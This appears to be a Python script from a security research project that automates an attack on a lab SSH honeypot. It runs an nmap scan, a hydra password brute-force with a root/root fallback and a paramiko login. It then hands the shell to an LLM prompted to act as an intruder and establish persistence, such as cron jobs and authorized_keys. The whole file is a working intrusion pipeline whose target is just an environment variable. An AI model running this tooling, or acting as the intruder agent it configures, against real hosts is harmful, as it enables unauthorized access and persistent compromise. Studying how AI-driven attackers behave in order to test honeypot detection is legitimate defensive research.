#!/usr/bin/env python3
"""
Capstone Phase 1 - AI-assisted attacker (Condition C)
Phases 1-3 are IDENTICAL to attack.py (nmap recon -> hydra brute -> paramiko login),
so the comparison to the scripted attacker is fair. Phase 4 is LLM-driven: the model
reads the honeypot's last shell output and chooses the next single command, looping
until it declares DONE or hits a safety cap. Same ground-truth log format as attack.py,
plus an AI-decision log (command + reasoning) for the paper.
 
AUTHORIZED USE ONLY: runs against an isolated lab honeypot on a host-only network.
Attack traffic stays on the isolated segment; only the LLM API call egresses.
"""
import subprocess, time, json, sys, os, re
from datetime import datetime, timezone
import paramiko
from openai import OpenAI
 
# ---------- CONFIG ----------
TARGET = os.environ.get("VICTIM_IP", "172.20.10.5")
PORT     = int(os.environ.get("HONEYPOT_PORT", "2222"))
USERLIST = "users.txt"
PASSLIST = "pass.txt"
GT_LOG   = "ground_truth.log"
GT_JSON  = "ground_truth.jsonl"
AI_LOG   = "ai_decisions.jsonl"
MODEL = "llama3.2:3b"   # swap to openai/gpt-oss-20b if this errors
MAX_CMDS = 12                      # safety cap on the AI command loop
# ----------------------------
 
session_id = datetime.now().strftime("%Y%m%d_%H%M%S")
OLLAMA_IP   = os.environ.get("OLLAMA_IP", "172.20.10.4")
OLLAMA_PORT = os.environ.get("OLLAMA_PORT", "11434")
client = OpenAI(base_url=f"http://{OLLAMA_IP}:{OLLAMA_PORT}/v1",
                api_key="ollama")
 
def log(phase, stage, action, detail=""):
    ts = datetime.now(timezone.utc).isoformat()
    line = f"{ts} | phase={phase} | stage={stage} | {action} | {detail}"
    print(line)
    with open(GT_LOG, "a") as f:
        f.write(line + "\n")
    with open(GT_JSON, "a") as f:
        f.write(json.dumps({"ts": ts, "session": session_id, "phase": phase,
                            "stage": stage, "action": action, "detail": detail,
                            "target": TARGET}) + "\n")
 
def ai_log(rec):
    rec = {"ts": datetime.now(timezone.utc).isoformat(), "session": session_id, **rec}
    with open(AI_LOG, "a") as f:
        f.write(json.dumps(rec) + "\n")
 
# ---------- phases 1-3 (same as attack.py) ----------
def phase1_recon():
    log("recon", 1, "ATTACK_START", f"target={TARGET} mode=AI")
    log("recon", 1, "nmap_scan_start", f"port {PORT}")
    try:
        out = subprocess.run(["nmap", "-sV", "-p", str(PORT), TARGET],
                             capture_output=True, text=True, timeout=120).stdout
        found = f"{PORT}/tcp" in out and "open" in out
        log("recon", 1, "nmap_scan_done", f"ssh_open={found}")
    except Exception as e:
        log("recon", 1, "nmap_error", str(e))
 
def phase2_bruteforce():
    log("login", 2, "hydra_start", f"{USERLIST} x {PASSLIST}")
    creds = None
    try:
        out = subprocess.run(["hydra", "-L", USERLIST, "-P", PASSLIST,
                              "-s", str(PORT), f"ssh://{TARGET}", "-t", "4", "-f"],
                             capture_output=True, text=True, timeout=300).stdout
        for ln in out.splitlines():
            if "login:" in ln and "password:" in ln:
                parts = ln.split()
                u = parts[parts.index("login:") + 1]
                p = parts[parts.index("password:") + 1]
                creds = (u, p)
                log("login", 2, "hydra_success", f"{u}/{p}")
                break
        if not creds:
            log("login", 2, "hydra_no_creds", "falling back to root/root")
            creds = ("root", "root")
    except Exception as e:
        log("login", 2, "hydra_error", str(e))
        creds = ("root", "root")
    return creds
 
def ssh_connect(user, pwd):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(TARGET, port=PORT, username=user, password=pwd,
              look_for_keys=False, allow_agent=False, timeout=30)
    return c
 
def phase3_login(creds):
    u, p = creds
    log("login", 2, "ssh_login_attempt", f"{u}/{p}")
    try:
        c = ssh_connect(u, p)
        log("login", 2, "ssh_login_success", f"{u}/{p}")
        return c
    except Exception as e:
        log("login", 2, "ssh_login_failed", str(e))
        return None
 
# ---------- interactive shell helpers ----------
def shell_read(chan, settle=1.2, max_bytes=65535):
    time.sleep(settle)
    out = ""
    while chan.recv_ready():
        out += chan.recv(max_bytes).decode(errors="ignore")
        time.sleep(0.3)
    return out
 
def shell_exec(chan, cmd):
    chan.send(cmd + "\n")
    return shell_read(chan)
 
# ---------- phase 4: AI-driven command loop ----------
SYSTEM_PROMPT = (
    "You are an automated penetration-testing agent operating in an AUTHORIZED, "
    "fully isolated lab against a single SSH host you have already logged into. "
    "Your objective: enumerate the host, then establish persistence, exactly as a "
    "real intruder would, so the defender's detection can be tested. "
    "Choose ONE Linux shell command at a time, based on the previous command's output. "
    "Prefer standard, non-destructive enumeration and persistence commands; never run "
    "anything that would wipe data or take the host down. "
    "Respond with ONLY a compact JSON object and nothing else, of the form: "
    '{"command": "<one shell command>", "reason": "<short why>", "done": false}. '
    'When the objective is complete respond {"command": "", "reason": "<why>", "done": true}.'
)
 
PERSIST_MARKERS = ("crontab", "authorized_keys", "rc.local", "/root/.ssh",
                   "systemctl", "/etc/cron", "/etc/init")
 
def extract_json(text):
    m = re.search(r"\{.*\}", text, re.DOTALL)
    if not m:
        return None
    try:
        return json.loads(m.group(0))
    except Exception:
        return None
 
def phase4_ai_loop(c):
    chan = c.invoke_shell()
    banner = shell_read(chan, settle=1.5)   # flush login banner/prompt
    messages = [
        {"role": "system", "content": SYSTEM_PROMPT},
        {"role": "user", "content":
            f"You are at an interactive shell. Initial prompt/banner:\n{banner[:1500]}\n"
            "Choose the first command."},
    ]
    for step in range(1, MAX_CMDS + 1):
        try:
            resp = client.chat.completions.create(
                model=MODEL, messages=messages, temperature=0.2, max_tokens=300)
            raw = resp.choices[0].message.content or ""
        except Exception as e:
            log("ai_command", 3, "ai_api_error", str(e))
            break
        choice = extract_json(raw)
        if not choice:
            log("ai_command", 3, "ai_parse_error", raw[:120])
            messages.append({"role": "user",
                             "content": "Invalid format. Reply with ONLY the JSON object."})
            continue
        cmd    = (choice.get("command") or "").strip()
        reason = (choice.get("reason") or "").strip()
        done   = bool(choice.get("done"))
        ai_log({"step": step, "command": cmd, "reason": reason, "done": done, "raw": raw[:500]})
        if done or not cmd:
            log("ai_command", 3, "ai_done", reason[:120])
            break
        stage = 4 if any(m in cmd for m in PERSIST_MARKERS) else 3
        phase = "persistence" if stage == 4 else "command_exec"
        log(phase, stage, "ai_cmd_run", cmd)
        log(phase, stage, "ai_cmd_reason", reason[:160])
        try:
            output = shell_exec(chan, cmd)
        except Exception as e:
            output = f"[exec error: {e}]"
            log(phase, stage, "ai_cmd_error", f"{cmd} :: {e}")
        messages.append({"role": "assistant", "content": raw})
        messages.append({"role": "user",
                         "content": f"Output of `{cmd}`:\n{output[:1500]}\nChoose the next command."})
        time.sleep(0.5)
    return chan
 
def main():
    cond = sys.argv[1] if len(sys.argv) > 1 else "C"
    log("meta", 0, "CONDITION", f"{cond} (AI attacker, model={MODEL})")
    phase1_recon()
    creds = phase2_bruteforce()
    c = phase3_login(creds)
    if c:
        phase4_ai_loop(c)
        c.close()
        log("meta", 0, "ATTACK_END", "session_closed")
    else:
        log("meta", 0, "ATTACK_END", "no_shell_access")
 
if __name__ == "__main__":
    main()

